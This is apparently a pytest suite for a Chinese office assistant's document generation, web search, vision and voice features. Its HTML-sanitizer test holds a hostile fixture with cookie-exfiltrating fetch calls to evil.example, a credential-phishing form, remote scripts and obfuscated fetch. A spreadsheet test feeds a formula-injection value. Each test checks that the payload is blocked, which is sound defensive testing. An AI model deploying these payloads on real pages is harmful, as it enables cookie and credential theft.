"""小聚办公工坊与多模态升级（U5/U6/U7/U8/U10/U11/U12）全面单元测试。

全部网络与视觉模型调用均在本地通过 mock/monkeypatch 完成，离线可重复 100% 通过。
"""
from __future__ import annotations

import base64
import io
import json
import stat
from zipfile import ZipFile

from docx import Document
import httpx
import numpy as np
from openpyxl import load_workbook
from PIL import Image, ImageDraw
from pptx import Presentation
import pymupdf
import pytest
from sqlalchemy import select

from app.core.config import settings
from app.core.response import BizError
from app.integration import llm
from app.models import SysUser
from app.services import (
    xiaoju_business_state as uploads,
    xiaoju_filework as filework,
    xiaoju_html_artifact as html_art,
    xiaoju_office as office,
    xiaoju_ppt_builder as ppt_builder,
    xiaoju_sessions as sessions,
    xiaoju_vision as vision,
    xiaoju_voice as voice,
    xiaoju_web as web,
    xiaoju_workspace as workspace,
)
from app.services.xiaoju_tools import XiaoJuTools


def _make_png(width: int = 320, height: int = 200, color: str = "white") -> bytes:
    buf = io.BytesIO()
    im = Image.new("RGB", (width, height), color)
    if width > 40 and height > 40:
        draw = ImageDraw.Draw(im)
        draw.rectangle([16, 16, width - 16, height - 16], outline="navy", width=3)
    im.save(buf, "PNG")
    return buf.getvalue()


@pytest.fixture
def office_tools(tmp_path, db, monkeypatch):
    monkeypatch.setattr(settings, "storage_dir", tmp_path / "files")
    monkeypatch.setattr(settings, "assistant_workspace_root", tmp_path / "workspaces")
    uid = db.scalar(select(SysUser.id).where(SysUser.wecom_userid == "chenjing"))
    t = XiaoJuTools(uid, session_id=sessions.create(uid)["id"])
    t.attachment_ids = []
    t.web_sources = [{"url": "https://www.gov.cn/zhengce/demo.htm", "title": "智慧校园建设指引"}]
    return t


# =====================================================================
# U5 · 商务级多版式 16:9 PPTX 生成引擎
# =====================================================================

def test_u5_ppt_multi_layout_and_native_charts_and_tables(office_tools):
    # 在本轮 tools.artifacts 中放入真实图表与表格，验证 create_proposal 自动融入 PPT
    assert office_tools.execute("render_chart_artifact", {
        "title": "季度回款趋势",
        "subtitle": "按季度统计",
        "chartType": "line",
        "unit": "万元",
        "categories": ["Q1", "Q2", "Q3", "Q4"],
        "series": [{"name": "回款额", "data": [120, 185, 240, 310]}],
    })["ok"]
    assert office_tools.execute("render_table_artifact", {
        "title": "重点项目明细",
        "subtitle": "实时汇总",
        "kpis": [{"label": "重点项目数", "value": "3 个", "tone": "up"}],
        "columns": [
            {"key": "name", "title": "项目名称"},
            {"key": "amount", "title": "合同额"},
            {"key": "status", "title": "状态"},
        ],
        "rows": [
            {"name": "实验中学智慧校园", "amount": 260, "status": "正常推进"},
            {"name": "二小海康巡检改造", "amount": 95, "status": "逾期受阻"},
            {"name": "职教中心校付通", "amount": 180, "status": "预警待核实"},
        ],
    })["ok"]

    result = filework.execute(office_tools, "create_proposal", {
        "title": "2026 年度智慧校园经营复盘汇报",
        "format": "pptx",
        "subtitle": "聚成数智 · 管理层审阅版",
        "kpis": [
            {"label": "年度合同总额", "value": "1,280 万", "note": "同比 +18.4%", "tone": "up"},
            {"label": "累计回款率", "value": "84.6%", "note": "目标 85%", "tone": "warn"},
            {"label": "高风险项目", "value": "2 项", "note": "需本周专项跟进", "tone": "down"},
        ],
        "sections": [
            {
                "heading": "核心目标与执行概览",
                "layout": "kpi",
                "kpis": [
                    {"label": "交付准时率", "value": "93.2%", "tone": "up"},
                    {"label": "客户满意度", "value": "4.8 / 5", "tone": "up"},
                ],
                "points": ["全年完成 14 所学校核心系统交付。", "建立标准化巡检与运维 SLA 机制。"],
            },
            {
                "heading": "现状与优化方案对比",
                "layout": "two_col",
                "left_title": "当前痛点",
                "right_title": "下阶段举措",
                "points": ["跨部门交付口径不统一", "回款节点人工跟踪易遗漏"],
                "right_points": ["全面启用小聚经营检查工作台", "设置回款超期自动红灯预警"],
            },
            {
                "heading": "各区域回款对比图",
                "layout": "chart",
                "chart": {
                    "chartType": "bar",
                    "unit": "万元",
                    "categories": ["华南区", "华东区", "西南区"],
                    "series": [
                        {"name": "目标", "data": [500, 420, 360]},
                        {"name": "实收", "data": [460, 395, 310]},
                    ],
                },
                "points": ["华南区完成率达 92%，居全公司首位。", "西南区受验收延期影响存在 50 万缺口。"],
            },
            {
                "heading": "核心里程碑排期表",
                "layout": "table",
                "table": {
                    "headers": ["阶段", "交付物", "责任部门", "状态"],
                    "rows": [
                        ["第一阶段", "需求确认与勘察", "运营部", "已完成"],
                        ["第二阶段", "海康设备安装调试", "技术部", "延期预警"],
                        ["第三阶段", "全校验收与回款核销", "商务部", "逾期高风险"],
                    ],
                },
                "points": [],
            },
            {
                "heading": "主要风险与行动项",
                "layout": "risk",
                "points": [
                    "高风险：二小项目验收受阻，需技术负责人本周现场排查。",
                    "行动项：下周三前完成全部合同回款台账核对并提交确认单。",
                ],
            },
        ],
        "source_numbers": [1],
    })

    assert result["ok"] and result["filename"].endswith(".pptx")
    assert result["reference_count"] == 1
    assert result["preview_meta"]["slide_count"] >= 9

    raw, _ = workspace.read_file(office_tools.user_id, office_tools.session_id, result["filename"])
    deck = Presentation(io.BytesIO(raw))

    # 16:9 尺寸检查（960 x 540 pt）
    assert round(deck.slide_width.pt) == 960
    assert round(deck.slide_height.pt) == 540

    # 所有元素严格不越出幻灯片边界
    for slide in deck.slides:
        for shape in slide.shapes:
            assert shape.top + shape.height <= deck.slide_height
            assert shape.left + shape.width <= deck.slide_width

    all_text = "\n".join(s.text for slide in deck.slides for s in slide.shapes if s.has_text_frame)
    # 自动目录页（> 3 节）
    assert "汇报目录" in all_text
    # KPI 卡片页
    assert "1,280 万" in all_text and "84.6%" in all_text
    # 双栏对比页
    assert "当前痛点" in all_text and "下阶段举措" in all_text
    # 风险与行动项页
    assert "主要风险与行动项" in all_text
    # 可点击参考出处页
    assert "智慧校园建设指引" in all_text

    # 验证原生图表（section 柱状图 + artifact 折线图 = 2 张原生图表）
    chart_shapes = [s for slide in deck.slides for s in slide.shapes if s.has_chart]
    assert len(chart_shapes) == 2

    # 验证原生表格（section 排期表 + artifact 重点项目明细 = 2 张原生表格）
    table_shapes = [s for slide in deck.slides for s in slide.shapes if s.has_table]
    assert len(table_shapes) == 2

    # 验证参考出处外部超链接与中文字体绑定存在于 pptx OOXML 包中
    with ZipFile(io.BytesIO(raw)) as zf:
        rels_blob = b"".join(zf.read(n) for n in zf.namelist() if n.endswith(".rels"))
        assert b"https://www.gov.cn/zhengce/demo.htm" in rels_blob
        slides_xml = b"".join(zf.read(n) for n in zf.namelist() if n.startswith("ppt/slides/slide") and n.endswith(".xml"))
        assert b"Noto Sans CJK SC" in slides_xml
        assert b"\xe5\xbe\xae\xe8\xbd\xaf\xe9\x9b\x85\xe9\xbb\x91" in slides_xml  # 微软雅黑 UTF-8


def test_u5_ppt_pie_chart_fallback_and_pagination():
    # 负值饼图必须自动降级为柱状图且不报错；超长文本自动防溢出分页
    raw = ppt_builder.build_presentation(
        "财务盈亏分析",
        sections=[
            {
                "heading": "盈亏分布",
                "layout": "chart",
                "chart": {
                    "chartType": "pie",
                    "categories": ["项目A", "项目B", "项目C"],
                    "series": [{"name": "净利", "data": [-10, 50, 80]}],
                },
                "points": ["存在亏损项目，自动降级为柱状图对比。"],
            },
            {
                "heading": "超长说明",
                "points": ["条款核对记录" * 160],
            },
        ],
    )
    deck = Presentation(io.BytesIO(raw))
    assert len(deck.slides) >= 4
    with ZipFile(io.BytesIO(raw)) as zf:
        chart_xml = zf.read("ppt/charts/chart1.xml")
        assert b"barChart" in chart_xml and b"pieChart" not in chart_xml


# =====================================================================
# U6 · Excel 专业化升级（安全服务端 =SUM + 摘要首页 + 预警高亮）
# =====================================================================

def test_u6_excel_safe_formulas_executive_summary_and_alert_styles():
    artifacts = [
        {
            "type": "table",
            "title": "回款台账",
            "subtitle": "2026 年 Q4 核对",
            "kpis": [
                {"label": "累计合同额", "value": "680,000.00 元", "tone": "up"},
                {"label": "逾期单数", "value": "1 单", "tone": "danger"},
            ],
            "columns": [
                {"key": "no", "title": "合同编号"},
                {"key": "year", "title": "年份"},
                {"key": "customer", "title": "客户名称"},
                {"key": "amount", "title": "合同金额"},
                {"key": "received", "title": "已回款"},
                {"key": "rate", "title": "回款率（%）"},
                {"key": "status", "title": "履约状态"},
                {"key": "remark", "title": "备注"},
            ],
            "rows": [
                {
                    "no": 1001, "year": 2026, "customer": "第一中学",
                    "amount": 250000.5, "received": 250000.5, "rate": 100,
                    "status": "无逾期 · 已结清", "remark": "=HYPERLINK(\"http://evil.example\")",
                },
                {
                    "no": 1002, "year": 2026, "customer": "实验小学",
                    "amount": 180000.0, "received": 90000.0, "rate": 50,
                    "status": "逾期受阻", "remark": "=1+1",
                },
                {
                    "no": 1003, "year": 2026, "customer": "职业学院",
                    "amount": 250000.0, "received": 200000.0, "rate": 80,
                    "status": "临期预警待核实", "remark": "正常",
                },
            ],
        },
        {
            "type": "chart",
            "title": "区域回款对比",
            "unit": "元",
            "chartType": "bar",
            "categories": ["华南", "华东"],
            "series": [{"name": "回款", "data": [340000, 200000]}],
        },
    ]

    buf = io.BytesIO()
    office._xlsx(artifacts, buf, title="Q4 回款经营报告", include_summary=True)
    book = load_workbook(io.BytesIO(buf.getvalue()), data_only=False)

    # 1. 最前面自动生成「核心经营摘要」封面 Sheet
    assert book.sheetnames[0] == "核心经营摘要"
    summary_ws = book["核心经营摘要"]
    summary_text = str(list(summary_ws.values))
    assert "Q4 回款经营报告" in summary_text
    assert "680,000.00 元" in summary_text
    # 验证目录导航内部超链接指向数据工作表
    hyperlinks = [cell.hyperlink.target for row in summary_ws.iter_rows() for cell in row if cell.hyperlink]
    assert any("1 回款台账" in link for link in hyperlinks)
    assert any("2 区域回款对比" in link for link in hyperlinks)

    # 2. 数据表：用户输入公式严格保存为纯文本，服务端安全生成 =SUM(...) 且跳过编号/年份/百分比列
    ws = book["1 回款台账"]
    assert ws["H2"].value == '=HYPERLINK("http://evil.example")' and ws["H2"].data_type == "s"
    assert ws["H3"].value == "=1+1" and ws["H3"].data_type == "s"

    # 第 5 行为合计行
    assert ws["A5"].value == "合计"
    assert not ws["B5"].value  # 年份列跳过
    assert ws["D5"].value == "=SUM(D2:D4)" and ws["D5"].data_type == "f"
    assert ws["E5"].value == "=SUM(E2:E4)" and ws["E5"].data_type == "f"
    assert not ws["F5"].value  # 百分比/回款率列跳过
    assert ws["D5"].number_format == "#,##0.00"
    assert ws["D2"].number_format == "#,##0.00"

    # 3. 异常 / 预警状态条件高亮（且“无逾期”绝不误标红灯）
    assert ws["G2"].fill.fgColor.rgb.endswith("FFFFFF") or ws["G2"].fill.fgColor.rgb.endswith(office.BLUE_PALE)
    assert ws["G3"].fill.fgColor.rgb.endswith(office.RED_BG)  # 逾期受阻 -> 柔和红
    assert ws["G4"].fill.fgColor.rgb.endswith(office.AMBER_BG)  # 临期预警 -> 柔和琥珀

    # 4. 图表表也生成了安全 =SUM(...) 且图表仅引用数据行（不含合计行 B4）
    chart_ws = book["2 区域回款对比"]
    assert chart_ws["A4"].value == "合计"
    assert chart_ws["B4"].value == "=SUM(B2:B3)" and chart_ws["B4"].number_format == "#,##0"
    assert len(chart_ws._charts) == 1
    ref_expr = chart_ws._charts[0].series[0].val.numRef.f
    assert "$B$2:$B$3" in ref_expr and "$B$4" not in ref_expr


# =====================================================================
# U7 · 安全交互式 HTML 简报 / 经营大屏工件
# =====================================================================

def test_u7_sanitize_html_blocks_all_xss_and_exfiltration_vectors():
    safe_png_b64 = base64.b64encode(_make_png(16, 16)).decode()
    malicious_html = f"""
    <!DOCTYPE html>
    <html>
    <head>
      <meta http-equiv="refresh" content="0;url=https://evil.example/phish">
      <link rel="stylesheet" href="https://evil.example/track.css">
      <base href="https://evil.example/">
      <style>
        @import url("https://evil.example/leak.css");
        .card {{ background: url(https://evil.example/pixel.png); color: #0F2747; width: expression(alert(1)); }}
      </style>
    </head>
    <body>
      <iframe src="https://evil.example/embed">evil frame</iframe>
      <object data="https://evil.example/a.swf"></object>
      <embed src="https://evil.example/b.swf" />
      <form action="https://evil.example/steal"><input type="password" name="pwd"><button type="submit">盗号</button></form>
      <img src="https://evil.example/tracker.gif" onerror="alert(1)" />
      <img src="//evil.example/proto-rel.png" />
      <img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSkvPg==" />
      <img src="data:image/png;base64,{safe_png_b64}" alt="安全内联图标" />
      <a href="javascript:alert(1)">危险链接1</a>
      <a href="&#106;avascript:alert(2)">危险链接2</a>
      <a href="vbscript:msgbox(1)">危险链接3</a>
      <a href="https://evil.example/out">外链</a>
      <a href="#section-kpi">页内锚点</a>
      <div onclick="fetch('https://evil.example/leak?c='+document.cookie)">点击陷阱</div>
      <input type="search" id="tbl-search" placeholder="筛选项目" oninput="filterTable(this.value)" />
      <script src="https://evil.example/remote.js"></script>
      <script>const c = document.cookie; fetch('https://evil.example', {{body: c}});</script>
      <script>window.parent.postMessage('steal', '*');</script>
      <script>window.top.location = 'https://evil.example';</script>
      <script>localStorage.getItem('jwt_token');</script>
      <script>const x = new XMLHttpRequest(); x.open('GET', '/api');</script>
      <script>navigator.sendBeacon('/leak', 'data');</script>
      <script>new WebSocket('wss://evil.example/ws');</script>
      <script>const f = window['fe' + 'tch']; f('/secret');</script>
      <script>new Function('alert(1)')();</script>
      <script>\\u0066etch('/unicode-bypass');</script>
      <script>
        function filterTable(keyword) {{
          const rows = document.querySelectorAll('tbody tr');
          rows.forEach(function(r) {{
            r.style.display = r.textContent.indexOf(keyword) >= 0 ? '' : 'none';
          }});
        }}
      </script>
      <section id="section-kpi"><table><tbody><tr><td>智慧校园项目</td></tr></tbody></table></section>
    </body>
    </html>
    """
    cleaned, warnings = html_art.sanitize_html_with_report(malicious_html, title="经营简报", subtitle="安全沙箱测试")

    # 强制注入 CSP 策略头与企业打印 CSS
    assert f'<meta http-equiv="Content-Security-Policy" content="{html_art.CSP_POLICY}">' in cleaned
    assert "@media print" in cleaned

    # 100% 拦截恶意标签、外链、跨帧、Cookie、存储与外传脚本
    forbidden_tokens = [
        "evil.example", "http://", "https://", "<iframe", "<object", "<embed", "<form",
        'http-equiv="refresh"', "javascript:", "vbscript:", "onerror=", "document.cookie",
        "window.parent", "window.top", "localStorage", "XMLHttpRequest", "sendBeacon",
        "WebSocket", "data:image/svg+xml", "@import", "expression(", "remote.js", "unicode-bypass", "new function",
    ]
    lower_cleaned = cleaned.lower()
    for token in forbidden_tokens:
        assert token.lower() not in lower_cleaned, f"检测到未拦截的危险内容: {token}"

    # 合法内联位图、页内锚点、本地搜索筛选控件与纯本地交互脚本完整保留
    assert f"data:image/png;base64,{safe_png_b64}" in cleaned
    assert 'href="#section-kpi"' in cleaned
    assert "function filterTable(keyword)" in cleaned
    assert 'type="search"' in cleaned
    assert len(warnings) >= 8


def test_u7_build_html_artifact_spec_and_currency_guard():
    assert html_art.HTML_ARTIFACT_SPEC["name"] == "render_html_artifact"
    blocked = html_art.build_html_artifact(
        "营收简报", "<div>100万元</div>", unverified_currency_check=lambda payload: "万元" in str(payload),
    )
    assert not blocked["ok"] and "金额单位" in blocked["message"]

    ok_res = html_art.build_html_artifact(
        "经营大屏",
        '<div class="jc-kpi-grid"><div class="jc-kpi-card">回款进度 86%</div></div>',
        subtitle="12 月经营看板",
        summary="核心项目整体可控，2 项待复核。",
    )
    assert ok_res["ok"] and ok_res["rendered"]
    assert ok_res["artifact"]["type"] == "html"
    assert ok_res["artifact"]["csp"] == html_art.CSP_POLICY
    assert "回款进度 86%" in ok_res["artifact"]["html"]


# =====================================================================
# U8 · 统一办公文件模型封装 (generate_unified_office)
# =====================================================================

@pytest.mark.parametrize("fmt", ["docx", "xlsx", "pptx", "pdf"])
def test_u8_generate_unified_office_all_four_formats(office_tools, fmt):
    sections = [
        {
            "heading": "季度经营总览",
            "points": ["本季度重点项目交付平稳。", "回款进度较上月提升 6 个百分点。"],
            "table": {"headers": ["区域", "合同额"], "rows": [["华南", 300], ["华东", 220]]},
        }
    ]
    artifacts = [
        {
            "type": "table",
            "title": "区域汇总",
            "columns": [{"key": "region", "title": "区域"}, {"key": "amt", "title": "合同额"}],
            "rows": [{"region": "华南", "amt": 300}, {"region": "华东", "amt": 220}],
            "kpis": [{"label": "合计", "value": "520"}],
        }
    ]
    res = office.generate_unified_office(
        fmt,
        "统一办公输出测试",
        subtitle="四格式统一引擎",
        text="# 季度经营总览\n\n- 交付平稳",
        sections=sections,
        artifacts=artifacts,
        refs=[("[1] 智慧校园建设指引 · www.gov.cn", "https://www.gov.cn/zhengce/demo.htm")],
        user_id=office_tools.user_id,
        session_id=office_tools.session_id,
    )
    assert res["format"] == fmt
    assert res["filename"].endswith(f".{fmt}")
    assert res["workspace_path"] == res["filename"]
    assert res["size"] == len(res["content"]) > 200
    assert res["preview_meta"]["format"] == fmt

    # 校验磁盘权限 0o600 与可读原件内容
    disk_path = workspace.folder(office_tools.user_id, office_tools.session_id) / res["workspace_path"]
    assert stat.S_IMODE(disk_path.stat().st_mode) == 0o600
    raw = disk_path.read_bytes()
    if fmt == "docx":
        doc = Document(io.BytesIO(raw))
        assert any("季度经营总览" in p.text for p in doc.paragraphs)
    elif fmt == "xlsx":
        wb = load_workbook(io.BytesIO(raw))
        assert wb.sheetnames[0] == "核心经营摘要"
        assert wb["1 区域汇总"]["B4"].value == "=SUM(B2:B3)"
    elif fmt == "pptx":
        deck = Presentation(io.BytesIO(raw))
        assert len(deck.slides) == res["preview_meta"]["slide_count"] >= 3
    elif fmt == "pdf":
        with pymupdf.open(stream=raw, filetype="pdf") as pdf_doc:
            assert len(pdf_doc) == res["preview_meta"]["page_count"] >= 1


def test_u8_generate_unified_office_rejects_invalid_format():
    with pytest.raises(BizError):
        office.generate_unified_office("exe", "非法格式", text="hello")


# =====================================================================
# U10 · 联网搜索补齐通用中文商业搜索源与正文提取优化
# =====================================================================

def test_u10_bocha_and_tavily_commercial_search_apis(monkeypatch):
    monkeypatch.delenv("XIAOJU_BRAVE_API_KEY", raising=False)
    monkeypatch.setenv("XIAOJU_BOCHA_API_KEY", "bocha-secret-key")
    monkeypatch.setenv("XIAOJU_TAVILY_API_KEY", "tavily-secret-key")
    calls = []

    def fake_post(url, payload, headers=None):
        calls.append((url, payload, headers))
        if "bochaai.com" in url:
            assert headers == {"Authorization": "Bearer bocha-secret-key"}
            assert payload["query"] == "海康威视 智慧校园 中标"
            return {
                "data": {
                    "webPages": {
                        "value": [
                            {
                                "name": "2026 智慧校园安防中标公告",
                                "url": "https://bid.example.com/notice/101",
                                "summary": "海康威视与合作伙伴中标智慧校园项目。",
                                "datePublished": "2026-08-10",
                            },
                            {
                                "name": "内网越权链接应丢弃",
                                "url": "http://127.0.0.1/admin",
                                "summary": "不应返回",
                            },
                        ]
                    }
                }
            }
        raise AssertionError("博查成功时不应重复请求 Tavily")

    monkeypatch.setattr(web, "_post_json", fake_post)
    monkeypatch.setattr(web, "_json", lambda *a, **k: pytest.fail("不应走免费源"))
    monkeypatch.setattr(web, "_html_get", lambda *a, **k: pytest.fail("不应走 HTML 源"))

    results = web.search("海康威视 智慧校园 中标", limit=5)
    assert len(results) == 1
    assert results[0]["source"] == "bid.example.com"
    assert results[0]["published_at"] == "2026-08-10"
    assert "bocha-secret-key" not in str(results)

    # 模拟博查超时 -> 自动降级到 Tavily
    def bocha_down_tavily_ok(url, payload, headers=None):
        if "bochaai.com" in url:
            raise httpx.ReadTimeout("bocha timeout")
        assert "api.tavily.com" in url
        assert headers == {"Authorization": "Bearer tavily-secret-key"}
        return {
            "results": [
                {
                    "title": "智慧校园行业竞争格局研报",
                    "url": "https://research.example.com/campus-2026",
                    "content": "行业最新招投标趋势分析。",
                    "published_date": "2026-09-01",
                }
            ]
        }

    monkeypatch.setattr(web, "_post_json", bocha_down_tavily_ok)
    fallback_res = web.search("智慧校园 招投标", limit=3)
    assert len(fallback_res) == 1 and fallback_res[0]["source"] == "research.example.com"
    assert "tavily-secret-key" not in str(fallback_res)


def test_u10_cn_free_fallback_bing_and_so360_with_url_sanitization(monkeypatch):
    for key in ("XIAOJU_BOCHA_API_KEY", "XIAOJU_TAVILY_API_KEY", "XIAOJU_BRAVE_API_KEY"):
        monkeypatch.delenv(key, raising=False)

    # 模拟政府/学术/GitHub/MDN 均无商业新闻结果，由 Bing CN + 360 搜索兜底承接
    def empty_json(url, params, headers=None):
        if "gov.cn" in url:
            return {"code": 200, "searchVO": {"catMap": {}}}
        if "crossref" in url:
            return {"message": {"items": []}}
        if "openalex" in url:
            return {"results": []}
        if "github" in url:
            return {"items": []}
        return {"documents": []}

    encoded_target = "a1" + base64.urlsafe_b64encode(b"https://news.example.com/tender-2026").decode().rstrip("=")
    bing_html = f"""
    <html><body><ol id="b_results">
      <li class="b_algo">
        <h2><a href="https://cn.bing.com/ck/a?u={encoded_target}">某市教育局智慧校园招投标公告</a></h2>
        <p>2026年某市教育局发布智慧校园招投标公开采购信息。</p>
      </li>
      <li class="b_algo">
        <h2><a href="http://10.0.0.8/internal">非法内网结果</a></h2>
        <p>智慧校园招投标内网地址应被过滤</p>
      </li>
      <li class="b_algo">
        <h2><a href="https://leak.example.com/p?api_key=abc">带敏感参数链接应过滤</a></h2>
        <p>智慧校园招投标</p>
      </li>
    </ol></body></html>
    """
    so360_html = """
    <html><body><ul class="result">
      <li class="res-list">
        <h3><a href="https://www.so.com/link?url=https%3A%2F%2Fbiz.example.com%2Fcampus-bid">智慧校园招投标行业动态汇总</a></h3>
        <p class="res-desc">最新智慧校园招投标与竞品中标动态。</p>
      </li>
    </ul></body></html>
    """

    def fake_html_get(url, params, headers=None):
        if "cn.bing.com" in url:
            return bing_html
        if "www.so.com" in url:
            return so360_html
        raise AssertionError(f"意外的 URL: {url}")

    monkeypatch.setattr(web, "_json", empty_json)
    monkeypatch.setattr(web, "_html_get", fake_html_get)

    rows = web.search("智慧校园 招投标", limit=5)
    sources = {r["source"] for r in rows}
    assert sources == {"news.example.com", "biz.example.com"}
    assert all("10.0.0.8" not in r["url"] and "api_key" not in r["url"] for r in rows)


def test_u10_read_public_url_strips_noise_and_prefers_article_main(monkeypatch):
    long_article = "智慧校园数字化建设进入高质量发展阶段，各地学校持续推进统一身份认证、安防巡检与财务核销联动。" * 4
    html = f"""
    <html>
      <head><title>行业观察 - 智慧校园</title></head>
      <body>
        <header>顶部全站导航 登录 注册</header>
        <nav>首页 产品 案例 联系我们</nav>
        <aside>侧边栏热门广告推荐 立即咨询</aside>
        <form><input value="搜索框噪点" /></form>
        <h1>智慧校园年度趋势</h1>
        <main><article><p>{long_article}</p></article></main>
        <div role="complementary">底部关联推荐链接</div>
        <footer>版权所有 2026 ICP备案号</footer>
      </body>
    </html>
    """
    monkeypatch.setattr(web, "_fetch_page", lambda url, deadline: (None, html))
    page = web.read_public_url("https://news.example.com/campus-trend")
    assert page["title"] == "行业观察 - 智慧校园"
    assert "智慧校园年度趋势" in page["text"]
    assert "智慧校园数字化建设进入高质量发展阶段" in page["text"]
    for noise in ("顶部全站导航", "首页 产品", "热门广告推荐", "版权所有", "关联推荐链接"):
        assert noise not in page["text"]


# =====================================================================
# U11 · 原生多模态视觉对话与专用视觉模型路由
# =====================================================================

def test_u11_vision_status_routing_and_multi_image_llm(monkeypatch, caplog):
    monkeypatch.setattr(settings, "llm_api_key", "")
    monkeypatch.setattr(settings, "llm_base_url", "")
    monkeypatch.setattr(settings, "llm_model", "")
    monkeypatch.setattr(settings, "llm_vision_model", "")
    assert vision.vision_status()["mode"] == "unconfigured"
    assert not vision.analyze_chat_images([("发票.png", _make_png())], "提取金额")["ok"]

    # 共用主模型模式
    monkeypatch.setattr(settings, "llm_api_key", "secret-vision-test-key")
    monkeypatch.setattr(settings, "llm_base_url", "https://model.example/v1")
    monkeypatch.setattr(settings, "llm_model", "main-omni-v1")
    st_shared = vision.vision_status()
    assert st_shared["available"] and not st_shared["dedicated"] and st_shared["mode"] == "shared"
    assert st_shared["model"] == "main-omni-v1"

    # 独立专用视觉模型模式
    monkeypatch.setattr(settings, "llm_vision_model", "dedicated-vl-pro")
    st_ded = vision.vision_status()
    assert st_ded["available"] and st_ded["dedicated"] and st_ded["mode"] == "dedicated"
    assert st_ded["model"] == "dedicated-vl-pro"

    captured_payloads = []
    original_client = httpx.Client

    def handler(request):
        body = json.loads(request.content)
        captured_payloads.append(body)
        return httpx.Response(200, json={
            "choices": [{
                "message": {"content": "【图像类型与概览】2 张发票截图。\n【关键事实与字段提取】发票1 金额 1,200；发票2 金额 800。"},
                "finish_reason": "stop",
            }]
        })

    monkeypatch.setattr(llm.httpx, "Client", lambda **kw: original_client(transport=httpx.MockTransport(handler), **kw))

    res = vision.analyze_chat_images(
        [("发票1.png", _make_png(400, 300)), ("发票2.png", _make_png(500, 320))],
        "请并排核对两张发票金额与差异",
        context_hint="差旅报销复核",
    )
    assert res["ok"] and res["dedicated_vision_model"] and res["model"] == "dedicated-vl-pro"
    assert res["image_count"] == 2
    assert "发票1 金额 1,200" in res["analysis"]
    assert "参考资料" in res["safety_notice"] and "核对原件" in res["safety_notice"]

    # 验证请求载荷中含防视觉 Prompt 注入系统提示词且准确传输 2 张 image_url
    sent = captured_payloads[0]
    assert sent["model"] == "dedicated-vl-pro"
    sys_msg = sent["messages"][0]["content"]
    assert "提示词注入" in sys_msg and "业务权限" in sys_msg
    user_parts = sent["messages"][1]["content"]
    img_parts = [p for p in user_parts if p["type"] == "image_url"]
    assert len(img_parts) == 2

    # 模拟超时日志脱敏（绝不泄露密钥）
    def timeout_handler(request):
        raise httpx.ReadTimeout("simulated timeout with secret-vision-test-key")

    monkeypatch.setattr(llm.httpx, "Client", lambda **kw: original_client(transport=httpx.MockTransport(timeout_handler), **kw))
    assert llm.vision_multi("sys", "check", [("a.png", _make_png())]) is None
    assert "secret-vision-test-key" not in caplog.text


def test_u11_vision_tool_enforces_attachment_scope_and_type(office_tools, monkeypatch):
    assert vision.VISION_TOOL_SPEC["name"] == "inspect_uploaded_images"
    monkeypatch.setattr(settings, "llm_api_key", "key")
    monkeypatch.setattr(settings, "llm_base_url", "https://model.example/v1")
    monkeypatch.setattr(settings, "llm_model", "vl-model")
    monkeypatch.setattr(llm, "vision_multi", lambda *a, **k: "【图像类型与概览】架构图。")

    # 未加入本轮 attachment_ids 的文件必须拒绝（403）
    unattached = uploads.upload(office_tools.user_id, "未选图.png", _make_png())
    with pytest.raises(BizError) as exc_unattached:
        vision.execute_inspect_uploaded_images(office_tools, [unattached["id"]], "看图")
    assert exc_unattached.value.http_status == 403

    # 非图片附件必须拒绝（400）
    txt_up = uploads.upload(office_tools.user_id, "说明.txt", b"plain text")
    office_tools.attachment_ids.append(txt_up["id"])
    with pytest.raises(BizError, match="不是支持的图片格式"):
        vision.execute_inspect_uploaded_images(office_tools, [txt_up["id"]], "看图")

    # 合法本轮图片附件正常分析
    img_up = uploads.upload(office_tools.user_id, "白板照片.png", _make_png(300, 200))
    office_tools.attachment_ids.append(img_up["id"])
    out = vision.execute_inspect_uploaded_images(office_tools, [img_up["id"]], "整理白板待办")
    assert out["ok"] and "架构图" in out["analysis"]


# =====================================================================
# U12 · 语音业务热词纠偏词典与分段优化
# =====================================================================

def test_u12_voice_hotword_corrections_preserve_names_and_places():
    # 业务专有名词准确纠偏
    raw = "你好，小菊，请帮我查一下智慧小园、海康微视、海康寻检、企业微心、柠檬匀、校富通和本月回宽核销以及招投表进度。"
    fixed = voice.apply_hotword_corrections(raw)
    assert fixed.startswith("你好，小聚，请帮我")
    for expected in ("智慧校园", "海康威视", "海康巡检", "企业微信", "柠檬云", "校付通", "回款核销", "招投标"):
        assert expected in fixed

    # 严禁误改正文中的人名与地名
    names_case = "你好，小橘，请帮我给小菊、张小局和李小橘安排去橘子洲出差的报销但。"
    fixed_names = voice.apply_hotword_corrections(names_case)
    assert fixed_names == "你好，小聚，请帮我给小菊、张小局和李小橘安排去橘子洲出差的报销单。"


def test_u12_voice_segment_split_finds_quiet_valley_and_capabilities():
    # 构造 30 秒音频：全程高幅语音信号，但在 19.0s~20.0s 有一段 1 秒静音谷底
    sr = voice.SAMPLE_RATE
    samples = np.full(30 * sr, 0.25, dtype="float32")
    samples[19 * sr:20 * sr] = 0.0001
    split = voice._find_split_point(samples, sr)
    assert 19 * sr <= split <= 20 * sr

    # 段间拼接平滑去重标点
    assert voice._join_segments(["第一段完成，", "，第二段继续。"]) == "第一段完成，第二段继续。"

    caps = voice.voice_capabilities()
    assert caps["max_seconds"] == 60
    assert caps["sample_rate"] == 16000
    assert caps["hotword_count"] == len(voice.HOTWORD_CORRECTIONS) >= 35
    assert isinstance(caps["available"], bool)


def test_u7_sanitize_html_direct_entrypoint():
    out = html_art.sanitize_html('<div><script>alert(document.cookie)</script><p>安全正文</p></div>')
    assert html_art.CSP_POLICY in out
    assert "安全正文" in out
    assert "document.cookie" not in out


def test_u8_unified_office_memory_mode_markdown_to_pptx_pdf_and_sections_to_xlsx():
    md = "# 经营月报\n\n- 本月回款稳步增长\n- 重点项目按期验收\n\n## 风险提示\n\n- 关注西南区验收进度"
    pptx_res = office.generate_unified_office("pptx", "月度汇报", text=md)
    assert pptx_res["workspace_path"] == "" and pptx_res["preview_meta"]["slide_count"] >= 3
    deck = Presentation(io.BytesIO(pptx_res["content"]))
    assert len(deck.slides) == pptx_res["preview_meta"]["slide_count"]

    pdf_res = office.generate_unified_office("pdf", "月度汇报", text=md)
    assert pdf_res["workspace_path"] == "" and pdf_res["preview_meta"]["page_count"] >= 1

    xlsx_res = office.generate_unified_office(
        "xlsx",
        "章节表格导出",
        sections=[
            {
                "heading": "部门预算",
                "points": [],
                "table": {"headers": ["部门", "预算"], "rows": [["运营部", 120], ["技术部", 180]]},
            }
        ],
    )
